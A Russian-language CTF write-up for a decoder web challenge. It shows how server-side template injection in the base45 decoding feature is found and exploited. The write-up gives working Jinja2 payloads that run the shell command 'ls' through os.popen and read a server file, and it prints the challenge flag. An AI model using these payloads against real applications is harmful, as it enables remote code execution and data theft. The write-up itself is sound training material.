
---
## Декодер  
> Автор: em3rc0mhk
---
«Иногда правда скрыта не в том, что написано, а в том, как это написано…»
Этот сервис умеет превращать зашифрованные строки во что-то читаемое: Base64, Hex, URL — всё под рукой. Одна из функций декодера работает… подозрительно гибко. Кажется, он не просто читает данные, а как будто понимает их.



## Решение

Подключаемся к сервису:

```text
http://[HOST]:[PORT]
```
  <img width="1919" height="928" alt="image" src="https://github.com/user-attachments/assets/51aa816d-ee29-4d64-aa76-e72cc6da9c29" />

1.  Видим перед собой окно для ввода текста, поле вывода. Тестируем различные кодировки и изучаем работу сайта
2. Видим, что при декодировании base45 у нас какие-то необычные ошибки в случае неправильного ввода
   <img width="592" height="249" alt="image" src="https://github.com/user-attachments/assets/adbe69fd-2cae-4fb2-9234-9c7e7156db0e" />
А так же отдельное поле при правильном декодировании
<img width="523" height="66" alt="image" src="https://github.com/user-attachments/assets/acf33153-dbc1-4ad9-a583-1180d30c0a02" />
4. Пробуем использовать базовые SSTI пэйлоады, начнём с {{7*7}}. Кодируем в base45 и полученый результат пробуем декодировать
<img width="359" height="319" alt="image" src="https://github.com/user-attachments/assets/fdb33fe9-a38e-448a-b6b2-42c48c7b1840" />
<img width="490" height="410" alt="image" src="https://github.com/user-attachments/assets/4660dad3-fbd0-4461-9f5a-9e7ec168bcb1" />
Как мы видим, наш код выполняется, далее определяем шаблонизатор. После этого используем пэйлоад {{config}} 
получаем <img width="544" height="227" alt="image" src="https://github.com/user-attachments/assets/b03c0d3f-6088-4e1c-ac06-090f520faae5" />

Ищем в интернете RCE пэйлоады для Jinja2, пробуем различные, в итоге обнаруживаем в каталоге файл secret.
```python
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('ls').read() }} 
```
<img width="527" height="53" alt="image" src="https://github.com/user-attachments/assets/761e628d-ef9e-4c5f-8bb1-fc0758d10702" />

далее с помощью ```{{lipsum.__globals__.__builtins__.open('./secret').read()}}``` читаем содержимое файла secret 
<img width="573" height="478" alt="image" src="https://github.com/user-attachments/assets/0ac833ee-9e67-4f28-9904-6cb5f388cfd7" />

ГОТОВО!
ГЛАВНОЕ - все пэйлоады кодируются в base45!
## Флаг

Кодовая фраза:

```text
M2FzeV9zMGx2M2RfU1NUMV9KaW5qNDI=
```






